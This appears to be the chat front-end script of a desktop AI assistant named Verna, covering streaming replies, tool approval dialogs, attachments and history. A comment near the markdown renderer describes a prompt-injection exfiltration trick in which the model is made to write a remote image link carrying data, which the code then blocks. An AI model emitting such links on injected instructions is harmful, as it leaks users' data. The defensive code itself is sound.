window.vernaUI = {
  onTexto(payload) {
    if (payload.conversation_id !== conversaAtivaId || payload.ui_request_id !== activeTextGeneration || !document.body.classList.contains('busy')) return;
    if (payload.kind === 'context') {
      const used = payload.used, max = payload.maximum;
      if (Number.isFinite(used) && Number.isFinite(max) && max > 0) {
        const rate = Number.isFinite(payload.rate) && payload.rate > 0 ? ` | ${payload.rate.toFixed(1)} tok/s` : '';
        const label = `ctx ${used}/${max} | ${(100 * used / max).toFixed(1)}%${rate}`;
        if (rate) window.vernaExperience?.liveRate(payload.rate);
        contextUsage.set(conversaAtivaId, label);
        document.getElementById('contextUsage').textContent = label;
      }
      return;
    }
    if (payload.kind === 'reset') {
      clearTextPreview();
      textPreviewRequest = payload.request_id;
      return;
    }
    if (payload.kind === 'keep') {
      // Text the model showed before calling tools: it was said, so it stays as a
      // message of its own instead of vanishing when the next round starts.
      if (payload.request_id === textPreviewRequest) {
        const shown = (textPreview?.firstChild?.textContent || '') + textPreviewValue;
        clearTextPreview();
        if (shown.trim()) addMessage('assistant', shown, chatScroll, {transient: true});
      }
      textPreviewRequest = payload.request_id;
      return;
    }
    if (payload.kind !== 'delta' || payload.request_id !== textPreviewRequest) return;
    if (!textPreview) {
      textPreview = document.createElement('div');
      textPreview.className = 'msg msg-assistant msg-stream';
      const bubble = document.createElement('div'); bubble.className = 'bubble';
      bubble.style.whiteSpace = 'pre-wrap'; textPreview.append(bubble);
      textPreview.setAttribute('aria-label', 'Resposta em geração');
      chatScroll.append(textPreview);
    }
    textPreviewValue += payload.text || '';
    if (!textPreviewFrame) textPreviewFrame = requestAnimationFrame(() => {
      textPreviewFrame = null;
      if (textPreview && textPreviewValue) {
        // Blocks of ~4 KB split at line breaks: each frame lays out only the
        // last block instead of re-breaking the whole answer (quadratic over a
        // long reply). textContent stays exactly the streamed text.
        const bubble = textPreview.firstChild;
        let block = bubble.lastChild;
        if (!block) { block = document.createElement('div'); block.append(document.createTextNode('')); bubble.append(block); }
        const node = block.firstChild;
        const cut = node.length > 4000 ? textPreviewValue.lastIndexOf('\n') : -1;
        if (cut >= 0) {
          node.appendData(textPreviewValue.slice(0, cut + 1));
          const next = document.createElement('div');
          next.append(document.createTextNode(textPreviewValue.slice(cut + 1)));
          bubble.append(next);
        } else node.appendData(textPreviewValue);
        textPreviewValue = '';
      }
      scrollToBottom('auto');
    });
  },
  onToolStart(payload) {
    window.vernaExperience?.toolStart(payload);
    setStatus("tool", `Usando ${payload.nome}`);
  },

  onToolResult(payload) {
    window.vernaExperience?.toolResult(payload);
    setStatus("thinking", "Pensando");
  },

  onConfirmNeeded(payload) {
    window.vernaExperience?.confirm(payload.nome);
    const context = payload.conversation_id
      ? `Conversa #${payload.conversation_id} · tarefa ${(payload.task_id || '').slice(0, 8)}`
      : '';
    showConfirm(payload.id, payload.nome, payload.args, context);
  },

  onConfirmExpired(id) {
    if (confirmRequestId === id) {
      confirmRequestId = null;
      hideConfirm();
    }
  },

  onMenuNeeded(payload) { showInteractiveMenu(payload); },

  // Hands-free voice: a recognized command is sent like a typed message.
  voiceSubmit(text) {
    input.value = text;
    input.dispatchEvent(new Event("input"));
    composer.requestSubmit();
  },

  onVoiceState(state) {
    const labels = {off: "Gravar mensagem", waiting: "Ouvindo 'Verna'…", listening: "Pode falar…",
      transcribing: "Transcrevendo…", thinking: "Pensando…", speaking: "Falando (Ctrl+Alt+V interrompe)", busy: "Pensando…", idle: null};
    const button = document.getElementById("voiceBtn");
    if (!button || labels[state] === null) return;
    button.dataset.handsfree = state;
    button.title = labels[state] || button.title;
  },
  onMenuExpired(id) { closeInteractiveMenu(id); },

  onProgressoAutonomo(payload) {
    // Another client's turn in this conversation must not land in this one.
    if (payload.conversation_id != null && payload.conversation_id !== conversaAtivaId) return;
    if (payload.ui_request_id != null && activeTextGeneration !== null
        && payload.ui_request_id !== activeTextGeneration) return;
    addMessage("progresso", payload.texto);
  },

  onPensamento(payload) {
    if (!document.body.classList.contains('busy') || activeTextGeneration === null) return;
    if (payload.conversation_id != null && payload.conversation_id !== conversaAtivaId) return;
    if (payload.ui_request_id != null && payload.ui_request_id !== activeTextGeneration) return;
    window.vernaExperience?.firstThought();
    if (!streamPensamento) {
      const row = document.createElement("div");
      row.className = "msg msg-thinking";
      const details = document.createElement("div");
      details.className = "thinking-stream is-open";
      const summary = document.createElement("button");
      summary.type = "button";
      summary.className = "thinking-stream-summary";
      summary.setAttribute("aria-expanded", "true");
      summary.textContent = "Pensamento";
      const body = document.createElement("div");
      body.className = "thinking-stream-text";
            body.id = `thinking-${activeTextGeneration}`;
            summary.setAttribute('aria-controls', body.id);
      summary.addEventListener("click", () => {
        const aberto = details.classList.toggle("is-open");
        summary.setAttribute("aria-expanded", String(aberto));
      });
      details.append(summary, body);
      row.appendChild(details);
      chatScroll.appendChild(row);
      streamPensamento = body;
      const userRow = [...chatScroll.querySelectorAll('.msg-user[data-message-index]')].at(-1);
      if (userRow) {
        if (!conversationThoughts.has(conversaAtivaId)) conversationThoughts.set(conversaAtivaId, new Map());
        conversationThoughts.get(conversaAtivaId).set(Number(userRow.dataset.messageIndex), row);
      }
      chatResizeObserver.observe(row);
    }
    queueThought(streamPensamento, payload.texto || '');
    scrollToBottom("auto");
  },
};


// =====================================================
// ELEMENTOS
// =====================================================

const bootScreen = document.getElementById("bootScreen");

const chatScroll = document.getElementById("chatScroll");
const composer = document.getElementById("composer");
const input = document.getElementById("input");
const sendBtn = document.getElementById("sendBtn");
const attachBtn = document.getElementById("attachBtn");
const attachChips = document.getElementById("attachChips");
const toolsMenuBtn = document.getElementById("toolsMenuBtn");
const toolsMenu = document.getElementById("toolsMenu");

const thinkingSelect = document.getElementById("thinkingSelect");
const autonomoSwitch = document.getElementById("autonomoSwitch");
const autonomoCancelBtn = document.getElementById("autonomoCancelBtn");

let pesquisaProfundaAtiva = false;
let streamPensamento = null;
// Keep transient reasoning attached to its turn across in-session history refreshes.
const conversationThoughts = new Map();
const contextUsage = new Map();
let textPreview = null, textPreviewRequest = null, textPreviewFrame = null, textPreviewValue = '';
let textGeneration = 0, activeTextGeneration = null;
// Requests whose answer this page already rendered from the send call itself;
// the workspace refresh must not rebuild the whole transcript for them.
const ownRenderedRequests = new Set();
function clearTextPreview() {
  if (textPreviewFrame) cancelAnimationFrame(textPreviewFrame);
  textPreviewFrame = null;
  textPreview?.remove(); textPreview = null;
  textPreviewRequest = null; textPreviewValue = '';
}
let thoughtFrame = null;
const thoughtChunks = new Map();
function queueThought(target, text) {
  const chunks = thoughtChunks.get(target) || []; chunks.push(text); thoughtChunks.set(target, chunks);
  if (thoughtFrame !== null) return;
  thoughtFrame = requestAnimationFrame(() => {
    thoughtFrame = null;
    flushThoughts();
  });
}

function flushThoughts() {
  if (thoughtFrame !== null) cancelAnimationFrame(thoughtFrame);
  thoughtFrame = null;
  for (const [body, parts] of thoughtChunks) {
    const followThought = body.scrollHeight - body.scrollTop - body.clientHeight < 48;
    if (!body.firstChild) body.append(document.createTextNode(''));
    body.firstChild.appendData(parts.join(''));
    if (followThought) body.scrollTop = body.scrollHeight;
  }
  thoughtChunks.clear();
  scrollToBottom('auto');
}

toolsMenuBtn.addEventListener("click", () => {
  const aberto = toolsMenu.hidden;
  toolsMenu.hidden = !aberto;
  toolsMenuBtn.setAttribute("aria-expanded", String(aberto));
});

toolsMenu.addEventListener("click", (event) => {
  const opcao = event.target.closest(".research-mode-option");
  if (!opcao) return;

  pesquisaProfundaAtiva = opcao.dataset.mode === "deep";
  for (const item of toolsMenu.querySelectorAll(".research-mode-option")) {
    const selecionado = item === opcao;
    item.classList.toggle("selected", selecionado);
    item.setAttribute("aria-pressed", String(selecionado));
  }
});

document.addEventListener("click", (event) => {
  if (!event.target.closest(".tools-menu-wrap")) {
    toolsMenu.hidden = true;
    toolsMenuBtn.setAttribute("aria-expanded", "false");
  }
});

document.addEventListener("keydown", (event) => {
  if (event.key === "Escape" && !toolsMenu.hidden) {
    toolsMenu.hidden = true;
    toolsMenuBtn.setAttribute("aria-expanded", "false");
    toolsMenuBtn.focus();
  }
});

const statusIndicator =
  document.getElementById("statusIndicator");
const statusText = document.getElementById("statusText");

const toolPopups = document.getElementById("toolPopups");

const convList = document.getElementById("convList");
const convNewBtn = document.getElementById("convNewBtn");
const convSearch = document.getElementById("convSearch");

const confirmOverlay = document.getElementById("confirmOverlay");
const confirmTool = document.getElementById("confirmTool");
const confirmArgs = document.getElementById("confirmArgs");
const confirmContext = document.getElementById("confirmContext");
const confirmError = document.getElementById("confirmError");
const confirmYes = document.getElementById("confirmYes");
const confirmNo = document.getElementById("confirmNo");


// =====================================================
// BOOT
// =====================================================

let bootFinished = false;

function finishBoot() {
  if (bootFinished) {
    return;
  }

  bootFinished = true;

  document.body.classList.remove("booting");
  document.body.classList.add("ready");

  if (bootScreen) {
    bootScreen.classList.add("leave");

    setTimeout(() => {
      bootScreen.remove();
    }, 260);
  }

  // Focus the composer only if Hiro hasn't already started using something else.
  setTimeout(() => {
    if (!document.activeElement || document.activeElement === document.body) input.focus();
  }, 100);
}


// A short beat for the logo, then straight to work.
window.addEventListener("load", () => {
  setTimeout(() => {
    finishBoot();
  }, 300);
});


// FALLBACK:
//
// se WebView fizer alguma palhaçada e o evento/load/timer
// não sair como esperado, a Verna NÃO fica presa na splash.
setTimeout(() => {
  finishBoot();
}, 1200);


// =====================================================
// AUTO-SCROLL
// =====================================================

let followLatest = true;
let scrollFrame = null;
let renderedConversation = null;
const readingPositions = new Map();
function saveReadingPosition() {
  if (renderedConversation == null) return;
  readingPositions.set(renderedConversation, {top: chatScroll.scrollTop, follow: followLatest,
    shown: chatScroll.querySelectorAll('.msg').length});
  if (readingPositions.size > 100) readingPositions.delete(readingPositions.keys().next().value);
}
chatScroll.addEventListener('scroll', () => {
  followLatest = chatScroll.scrollHeight - chatScroll.scrollTop - chatScroll.clientHeight < 100;
  const jump = document.getElementById('jumpToLatest');
  if (jump) jump.hidden = followLatest;
}, {passive: true});

function scrollToBottom(behavior = "smooth", force = false) {
  if (!followLatest && !force) return;
  if (force) followLatest = true;
  if (scrollFrame !== null) return;
  scrollFrame = requestAnimationFrame(() => {
      scrollFrame = null;
      if (!followLatest || chatScroll.classList.contains('is-empty')) return;
      chatScroll.scrollTo({
        top: chatScroll.scrollHeight,
        behavior: 'auto',
      });
  });
}


function normalizarUrlVisual(url, imagem = false) {
  const valor = String(url || "").trim();
  if (/^https?:\/\//i.test(valor)) {
    return valor;
  }

  if (/^file:\/\//i.test(valor)) {
    const caminho = valor.slice(7).replace(/\\/g, "/");
    return `file:///${caminho.replace(/^\/+/, "")}`;
  }

  if (/^[A-Za-z]:[\\/]/.test(valor)) {
    return `file:///${valor.replace(/\\/g, "/")}`;
  }

  return imagem ? "" : valor;
}


// Remote images in model output are a data-exfiltration channel: a prompt
// injection in a page or file can make the model write ![](https://host/?d=...)
// and the request would go out on render, again on every history reload.
// DOMPurify parses in an inert document, so stripping the src there means no
// request is made; the user can still load one image explicitly.
const REMOTE_IMAGE_ATTR = 'data-verna-remote-src';
if (window.DOMPurify && !window.__vernaRemoteImageHook) {
  window.__vernaRemoteImageHook = true;
  DOMPurify.addHook('afterSanitizeAttributes', (node) => {
    if (node.nodeName === 'IMG' && /^https?:/i.test(node.getAttribute('src') || '')) {
      node.setAttribute(REMOTE_IMAGE_ATTR, node.getAttribute('src'));
      node.removeAttribute('src');
    }
  });
}

function remoteImagePlaceholder(image) {
  const url = image.getAttribute(REMOTE_IMAGE_ATTR);
  let host = url;
  try { host = new URL(url).host; } catch (_) { /* keep the raw text */ }
  const button = document.createElement('button');
  button.type = 'button';
  button.className = 'remote-image-load';
  button.textContent = `Carregar imagem externa (${host})`;
  button.title = url;
  button.addEventListener('click', () => {
    const loaded = document.createElement('img');
    loaded.alt = image.getAttribute('alt') || '';
    loaded.className = 'chat-image';
    loaded.referrerPolicy = 'no-referrer';
    loaded.src = url;
    button.replaceWith(loaded);
  }, {once: true});
  return button;
}

function renderizarTextoFormatado(container, texto) {
  window.vernaDiagnostics?.count('markdown');
  if (window.marked && window.DOMPurify) {
    const source = String(texto || "");
    container.innerHTML = DOMPurify.sanitize(window.vernaMath ? vernaMath.parse(source) : marked.parse(source, {breaks: true, gfm: true}), {
      FORBID_TAGS: ['style', 'iframe', 'object', 'embed', 'form', 'input', 'button', 'textarea'],
      FORBID_ATTR: ['style', 'srcset'], ALLOW_DATA_ATTR: false
    });
    for (const link of container.querySelectorAll('a')) {
      if (!/^https?:/i.test(link.getAttribute('href') || '')) link.removeAttribute('href');
      else { link.target = '_blank'; link.rel = 'noopener noreferrer'; }
    }
    for (const image of container.querySelectorAll('img')) {
      if (image.hasAttribute(REMOTE_IMAGE_ATTR)) { image.replaceWith(remoteImagePlaceholder(image)); continue; }
      const src = normalizarUrlVisual(image.getAttribute('src'), true);
      if (!src) image.remove();
      else { image.src = src; image.loading = 'lazy'; image.className = 'chat-image'; }
    }
    for (const code of container.querySelectorAll('pre code')) {
      if (window.hljs) hljs.highlightElement(code);
      const copy = document.createElement('button'); copy.type = 'button'; copy.textContent = 'Copiar código';
      copy.className = 'copy-code'; copy.addEventListener('click', () => window.vernaWorkspace?.copy(code.textContent));
      code.parentElement.append(copy);
    }
    window.vernaMath?.render(container);
    return;
  }
  const fonte = String(texto || "");
  const padrao = /!\[([^\]]*)\]\(([^)]+)\)|\*\*([^*]+)\*\*|__([^_]+)__|`([^`]+)`/g;
  let inicio = 0;
  let encontrado;

  while ((encontrado = padrao.exec(String(texto || ""))) !== null) {
    if (encontrado.index > inicio) {
      container.appendChild(document.createTextNode(fonte.slice(inicio, encontrado.index)));
    }

    if (encontrado[2] !== undefined) {
      const src = normalizarUrlVisual(encontrado[2], true);
      if (src && /^https?:/i.test(src)) {
        const remote = document.createElement("img");
        remote.setAttribute(REMOTE_IMAGE_ATTR, src);
        remote.alt = encontrado[1] || "";
        container.appendChild(remoteImagePlaceholder(remote));
      } else if (src) {
        const imagem = document.createElement("img");
        imagem.className = "chat-image";
        imagem.src = src;
        imagem.alt = encontrado[1] || "Imagem enviada pela Verna";
        imagem.loading = "lazy";
        imagem.addEventListener("error", () => {
          imagem.replaceWith(document.createTextNode(`[Imagem indisponível: ${encontrado[1] || src}]`));
        });
        container.appendChild(imagem);
      } else {
        container.appendChild(document.createTextNode(encontrado[0]));
      }
    } else if (encontrado[3] !== undefined || encontrado[4] !== undefined) {
      const forte = document.createElement("strong");
      forte.textContent = encontrado[3] ?? encontrado[4];
      container.appendChild(forte);
    } else {
      const codigo = document.createElement("code");
      codigo.textContent = encontrado[5];
      container.appendChild(codigo);
    }

    inicio = padrao.lastIndex;
  }

  if (inicio < fonte.length) {
    container.appendChild(document.createTextNode(fonte.slice(inicio)));
  }
}


function addMessage(role, texto, parent = chatScroll, metadata = {}) {
  window.vernaDiagnostics?.count('message-row');
  const row = document.createElement("div");

  row.className = `msg msg-${role}`;
  // History is assembled in a fragment; only arrivals receive motion.
  if (parent === chatScroll) row.classList.add('msg-arriving');
  if (role === 'assistant' || role === 'user') {
    row.dataset.conversationId = conversaAtivaId ?? '';
    if (metadata.id != null) row.dataset.messageId = metadata.id;
    // A transient row (text kept from a round before tool calls) is not a stored
    // message: an index would shift every later row's match with the database.
    if (parent === chatScroll && !metadata.transient) {
      const last = chatScroll.querySelector('[data-message-index]:last-of-type') || [...chatScroll.querySelectorAll('[data-message-index]')].at(-1);
      row.dataset.messageIndex = last ? Number(last.dataset.messageIndex) + 1 : historyOffset;
    }
  }


  const bubble = document.createElement("div");

  bubble.className = "bubble";
  renderizarTextoFormatado(bubble, texto);


  row.appendChild(bubble);
  if (role === 'assistant' || role === 'user') {
    const actions = document.createElement('div'); actions.className = 'message-actions';
    const content = document.createElement('div'); content.className = 'message-content';
    while (bubble.firstChild) content.append(bubble.firstChild);
    bubble.append(content);
    const options = [['Copiar', () => window.vernaWorkspace?.copy(content.innerText)]];
    const more = document.createElement('details'); more.className = 'message-menu';
    const summary = document.createElement('summary'); summary.textContent = 'Mais'; summary.setAttribute('aria-label', 'Mais ações da mensagem');
    const menu = document.createElement('div'); menu.className = 'message-menu-items';
    more.append(summary, menu);
    const extra = [['Copiar como Markdown', () => window.vernaWorkspace?.copy(texto)]];
    if (role === 'assistant') extra.push(['Ouvir', () => window.vernaWorkspace?.speak(texto)], ['Parar voz', () => window.vernaWorkspace?.stopSpeech()]);
    for (const [label, run] of options) {
      const button = document.createElement('button'); button.type = 'button'; button.textContent = label;
      button.addEventListener('click', run); actions.append(button);
    }
    for (const [label, run] of extra) {
      const b = document.createElement('button'); b.type = 'button'; b.textContent = label;
      b.onclick = async () => { b.disabled = true; try { await run(); } catch (e) { window.vernaWorkspace?.toast(e.message, {type: 'error'}); } finally { b.disabled = false; more.open = false; summary.focus(); } };
      menu.append(b);
    }
    more.addEventListener('keydown', event => { if (event.key === 'Escape') { event.stopPropagation(); more.open = false; summary.focus(); } });
    actions.append(more);
    bubble.append(actions);
  }

  parent.appendChild(row);
  window.dispatchEvent(new CustomEvent('verna:message', {detail: {row, role, metadata}}));
  chatResizeObserver.observe(row);


  if (parent === chatScroll) scrollToBottom("auto");
  return row;
}


// acompanha mudanças no tamanho interno do chat
const chatResizeObserver = new ResizeObserver(() => {
  scrollToBottom("auto");
});

chatResizeObserver.observe(chatScroll);


// =====================================================
// SCROLLBAR AUTO-HIDE
// =====================================================

let scrollHideTimer = null;


function showScrollbarTemporarily() {
  chatScroll.classList.add("scrolling");


  if (scrollHideTimer) {
    clearTimeout(scrollHideTimer);
  }


  scrollHideTimer = setTimeout(() => {
    chatScroll.classList.remove("scrolling");
  }, 850);
}


chatScroll.addEventListener(
  "scroll",
  () => {
    showScrollbarTemporarily();
  },
  {
    passive: true,
  }
);


chatScroll.addEventListener(
  "wheel",
  () => {
    showScrollbarTemporarily();
  },
  {
    passive: true,
  }
);


chatScroll.addEventListener("pointermove", (event) => {
  const rect = chatScroll.getBoundingClientRect();


  // mostra só quando o mouse chega perto da direita
  if (rect.right - event.clientX < 28) {
    showScrollbarTemporarily();
  }
});


// =====================================================
// STATUS
// =====================================================

function setStatus(kind, texto) {
  window.vernaExperience?.status(kind, texto);
  statusIndicator.className =
    `status-indicator${kind ? " " + kind : ""}`;

  statusText.textContent = texto;

  statusText.classList.remove("status-change");

  void statusText.offsetWidth;

  statusText.classList.add("status-change");
}


// =====================================================
// TOOL POPUPS
// =====================================================

const toolEntries = new Map();


function formatArgs(args) {
  const text = Object.entries(args || {})
    .map(([key, value]) => {
      let formatted;


      if (typeof value === "string") {
        formatted = value;
      } else {
        formatted = JSON.stringify(value);
      }


      return `${key}=${formatted}`;
    })
    .join(", ");


  // impede URL/query gigante de destruir o popup
  if (text.length > 220) {
    return `${text.slice(0, 217)}...`;
  }


  return text;
}


function pushToolReference(nome, popup) {
  const queue = toolEntries.get(nome) || [];


  queue.push(popup);


  toolEntries.set(nome, queue);
}


function takeToolReference(nome) {
  const queue = toolEntries.get(nome);


  if (!queue || queue.length === 0) {
    return null;
  }


  const popup = queue.shift();


  if (queue.length === 0) {
    toolEntries.delete(nome);
  } else {
    toolEntries.set(nome, queue);
  }


  return popup;
}


function addToolEntry(nome, args) {
  const popup = document.createElement("div");

  popup.className = "tool-popup";


  const label = document.createElement("span");

  label.className = "tool-popup-name";
  label.textContent = nome;


  popup.appendChild(label);


  const argText = formatArgs(args);


  if (argText) {
    popup.appendChild(
      document.createTextNode(` · ${argText}`)
    );
  }


  toolPopups.appendChild(popup);


  pushToolReference(nome, popup);
}


function markToolDone(nome) {
  const popup = takeToolReference(nome);


  if (!popup) {
    return;
  }


  // deixa visível por um instante depois de terminar
  setTimeout(() => {
    popup.classList.add("done");


    setTimeout(() => {
      popup.remove();
    }, 230);

  }, 800);
}


// =====================================================
// CONFIRMAÇÃO
// =====================================================

// The approval is a native modal <dialog>: it sits in the top layer above any
// other open panel, makes the page behind it inert and traps focus. Closing it
// any way other than an answer (Esc, a forced close) counts as Cancelar, so the
// worker never waits on a request nobody can see.
let confirmRequestId = null;
let confirmSending = false;
let confirmReturnFocus = null;
let confirmPreviousTitle = null;
const confirmConversation = document.getElementById("confirmConversation");

function showConfirm(id, nome, args, context = "") {
  confirmRequestId = id;
  confirmSending = false;
  confirmTool.textContent = nome === 'approve_actions' ? 'Aprovar estas ações uma vez' : nome;
  confirmConversation.hidden = nome === 'approve_actions';
  confirmContext.textContent = context;
  confirmContext.hidden = !context;
  confirmArgs.textContent = formatConfirmArgs(args);
  confirmArgs.scrollTop = 0;
  confirmError.hidden = true;
  confirmOverlay.removeAttribute("aria-busy");

  openConfirmDialog();
  // Safe default: Enter or Space right after the dialog opens cancels.
  confirmNo.focus();
}

// One "key: value" line per argument. Text keeps its real line breaks so file
// contents read as written instead of a JSON string full of \n escapes.
function formatConfirmArgs(args) {
  if (!args || typeof args !== "object" || Array.isArray(args)) return JSON.stringify(args ?? {}, null, 2);
  const entries = Object.entries(args);
  if (!entries.length) return "(sem parâmetros)";
  return entries.map(([key, value]) => {
    if (typeof value === "string") return value.includes("\n") ? `${key}:\n${value}` : `${key}: ${value}`;
    return `${key}: ${JSON.stringify(value, null, 2)}`;
  }).join("\n");
}

function openConfirmDialog() {
  if (!confirmOverlay.open) {
    confirmReturnFocus = document.activeElement;
    confirmOverlay.showModal();
  }
  // The taskbar shows the title, so a pending approval is visible while
  // Verna sits behind other windows.
  if (confirmPreviousTitle === null) confirmPreviousTitle = document.title;
  document.title = `Aprovação pendente · ${confirmPreviousTitle}`;
}

function hideConfirm() {
  if (confirmOverlay.open) confirmOverlay.close();
}

confirmOverlay.addEventListener("close", () => {
  if (confirmRequestId !== null && !confirmSending) {
    // Closed without an answer: deny instead of leaving the worker waiting.
    answerConfirm(false, { reopenOnError: true });
  }
  if (confirmPreviousTitle !== null) {
    document.title = confirmPreviousTitle;
    confirmPreviousTitle = null;
  }
  const target = confirmReturnFocus;
  confirmReturnFocus = null;
  if (target?.isConnected && typeof target.focus === "function") target.focus({ preventScroll: true });
});

// A native modal still lets Tab leave the page; keep it cycling inside.
confirmOverlay.addEventListener("keydown", (event) => {
  if (event.key !== "Tab") return;
  const stops = [confirmArgs, confirmNo, confirmConversation, confirmYes].filter((el) => !el.hidden);
  const index = stops.indexOf(document.activeElement);
  const next = event.shiftKey
    ? (index <= 0 ? stops.length - 1 : index - 1)
    : (index === -1 || index === stops.length - 1 ? 0 : index + 1);
  event.preventDefault();
  stops[next].focus();
});

confirmOverlay.addEventListener("cancel", (event) => {
  event.preventDefault();
  answerConfirm(false);
});

async function answerConfirm(value, { reopenOnError = false } = {}) {
  const id = confirmRequestId;
  if (id === null || confirmSending) return;
  confirmSending = true;
  confirmOverlay.setAttribute("aria-busy", "true");
  try {
    // false means the request was already resolved elsewhere (phone, timeout,
    // interruption); the dialog closes either way.
    await window.pywebview.api.responder_confirmacao(id, value);
    if (confirmRequestId === id) {
      confirmRequestId = null;
      hideConfirm();
    }
  } catch (error) {
    console.warn("Confirmation answer failed", error);
    if (confirmRequestId !== id) return;
    confirmSending = false;
    confirmOverlay.removeAttribute("aria-busy");
    confirmError.textContent = "A resposta não chegou à Verna. Escolha de novo; ela continua esperando.";
    confirmError.hidden = false;
    if (reopenOnError) openConfirmDialog();
    const retry = value === true ? confirmYes : value === "conversation" ? confirmConversation : confirmNo;
    retry.focus();
  }
}

confirmYes.addEventListener("click", () => answerConfirm(true));
// Approves and remembers this tool/action for the rest of the conversation.
confirmConversation.addEventListener("click", () => answerConfirm("conversation"));
confirmNo.addEventListener("click", () => answerConfirm(false));


// =====================================================
// ANEXOS
// =====================================================

let anexosSelecionados = []; // [{ path, nome }]

function nomeDoArquivo(caminho) {
  const partes = caminho.split(/[\\/]/);
  return partes[partes.length - 1] || caminho;
}

function renderizarAnexos() {
  window.vernaDiagnostics?.count('attachment-list');
  attachChips.innerHTML = "";
  attachChips.hidden = anexosSelecionados.length === 0;

  anexosSelecionados.forEach((anexo, indice) => {
    const chip = document.createElement("div");
    chip.className = "attach-chip";

    const nome = document.createElement("button"); nome.type='button';
    nome.className = "attach-chip-name";
    nome.textContent = anexo.nome;
    nome.title = anexo.path;
    nome.onclick=()=>window.vernaFiles?.preview(anexo);
    if(anexo.thumbnail){const image=document.createElement('img');image.src=anexo.thumbnail;image.alt='';image.className='attach-thumbnail';chip.append(image);}
    if(anexo.supported===false){chip.classList.add('attachment-invalid');nome.title=anexo.reason;}
    const info=document.createElement('span');info.className='attach-chip-info';
    const sizeText=anexo.size==null?'tamanho indisponível':anexo.size<1024?`${anexo.size} B`:new Intl.NumberFormat('pt-BR',{maximumFractionDigits:1}).format(anexo.size/1024)+' KB';
    info.textContent=`${anexo.extension||nomeDoArquivo(anexo.path).split('.').pop()} · ${sizeText}${anexo.supported===false?' · incompatível':''}`;

    const remover = document.createElement("button");
    remover.className = "attach-chip-remove";
    remover.type = "button";
    remover.textContent = "✕";
    remover.setAttribute('aria-label',`Remover ${anexo.nome}`);
    remover.addEventListener("click", () => {
      anexosSelecionados.splice(indice, 1);
      renderizarAnexos();
    });

    chip.appendChild(nome);
    chip.appendChild(info);
    chip.appendChild(remover);
    attachChips.appendChild(chip);
  });
}

attachBtn.addEventListener("click", async () => {
  toolsMenu.hidden = true;
  toolsMenuBtn.setAttribute("aria-expanded", "false");
  attachBtn.disabled = true;

  try {
    const caminhos = await window.pywebview.api.escolher_arquivos();

    if(window.vernaFiles)await vernaFiles.addPaths(caminhos||[]);
    else for (const caminho of caminhos || []) {
      if (!anexosSelecionados.some((a) => a.path === caminho)) {
        anexosSelecionados.push({ path: caminho, nome: nomeDoArquivo(caminho) });
      }
    }

    renderizarAnexos();
  } catch(error) {window.vernaWorkspace?.toast(error.message,{type:'error'});} finally {
    attachBtn.disabled = false;
    input.focus();
  }
});


// =====================================================
// CONVERSAS (SIDEBAR)
// =====================================================

let conversaAtivaId = null;

function limparChat() {
  followLatest = true;
  chatResizeObserver.disconnect();
  chatResizeObserver.observe(chatScroll);
  chatScroll.innerHTML = "";
  thoughtChunks.clear();
}

let historyMessages = [], historyOffset = 0;
let historyLoad = Promise.resolve();
let historyRenderVersion = 0;
function historyRow(index, parent) {
  const message = historyMessages[index];
  const row = addMessage(message.role === 'assistant' ? 'assistant' : 'user', message.content, parent, message);
  row.dataset.messageIndex = index;
  const thought = conversationThoughts.get(conversaAtivaId)?.get(index);
  if (message.role === 'user' && thought) {
    parent.append(thought);
    chatResizeObserver.observe(thought);
  }
}
function historyButton() {
  chatScroll.querySelector('#loadEarlierMessages')?.remove();
  if (!historyOffset) return;
  const b = document.createElement('button'); b.type = 'button'; b.id = 'loadEarlierMessages';
  b.textContent = `Carregar mensagens anteriores (${historyOffset})`;
  b.onclick = () => loadEarlierMessages(Math.max(0, historyOffset - 120));
  chatScroll.prepend(b);
}
async function fetchEarlierMessages(start) {
  if (start >= historyOffset) return;
  const cid = conversaAtivaId;
  while (start < historyOffset && !historyMessages[start]) {
    const pageStart = Math.max(start, historyOffset - 120);
    const page = await window.vernaWorkspace.call('conversation_messages', {conversation_id:cid,offset:pageStart,limit:Math.min(120,historyOffset-pageStart)});
    if (cid !== conversaAtivaId) return;
    if (!page.messages.length) break;
    page.messages.forEach((m,i)=>historyMessages[page.offset+i]=m);
    // Render one bounded page at a time, keeping global message indices.
    renderEarlierMessages(page.offset);
  }
  if (historyMessages[start]) renderEarlierMessages(start);
}
function loadEarlierMessages(start) {
  const cid = conversaAtivaId;
  historyLoad = historyLoad.catch(()=>{}).then(()=>cid===conversaAtivaId ? fetchEarlierMessages(start) : undefined);
  return historyLoad.catch(e=>window.vernaWorkspace?.toast(e.message,{type:'error'}));
}
function renderEarlierMessages(start) {
  if (start >= historyOffset) return;
  const anchor = chatScroll.querySelector('.msg'), y = anchor?.getBoundingClientRect().top;
  followLatest = false;
  const fragment = document.createDocumentFragment();
  for (let i = start; i < historyOffset; i++) historyRow(i, fragment);
  historyOffset = start;
  chatScroll.prepend(fragment); historyButton();
  if (anchor && y != null) chatScroll.scrollTop += anchor.getBoundingClientRect().top - y;
  document.getElementById('jumpToLatest').hidden = false;
}
window.vernaHistory = {reveal(index) { return loadEarlierMessages(Math.max(0, Math.min(index, historyOffset))); }, get offset() { return historyOffset; }};

function carregarMensagens(mensagens, recovery = null, page = null) {
  document.getElementById('contextUsage').textContent = contextUsage.get(conversaAtivaId) || 'ctx —';
  const renderVersion = ++historyRenderVersion;
  clearTextPreview();
  const diagnostic=window.vernaDiagnostics?.start('history-render');
  if (renderedConversation === conversaAtivaId) saveReadingPosition();
  if (!readingPositions.has(conversaAtivaId) && recovery?.position) readingPositions.set(conversaAtivaId, recovery.position);
  const position = readingPositions.get(conversaAtivaId);
  flushThoughts();
  streamPensamento = null;
  limparChat();
  renderedConversation = conversaAtivaId;
  followLatest = position?.follow ?? true;
  historyMessages = page ? new Array(page.total) : (mensagens || []);
  if (page) (mensagens || []).forEach((m,i)=>historyMessages[page.offset+i]=m);
  historyOffset = page ? page.offset : Math.max(0, historyMessages.length - Math.max(120, position?.shown || 120));
  if (!page && position?.anchor_id && !position.follow) {
    const index = historyMessages.findIndex(m => m.id === position.anchor_id);
    if (index >= 0) historyOffset = Math.min(historyOffset, index);
  }
  const fragment = document.createDocumentFragment();
  for (let i = historyOffset; i < historyMessages.length; i++) historyRow(i, fragment);
  chatScroll.append(fragment);
  historyButton();
  if (position && !position.follow) chatScroll.scrollTop = position.top;
  if (position?.anchor_id && !position.follow) {
    const anchor = chatScroll.querySelector(`[data-message-id="${Number(position.anchor_id)}"]`);
    if (anchor) chatScroll.scrollTop += anchor.getBoundingClientRect().top - chatScroll.getBoundingClientRect().top - position.anchor_offset;
  }
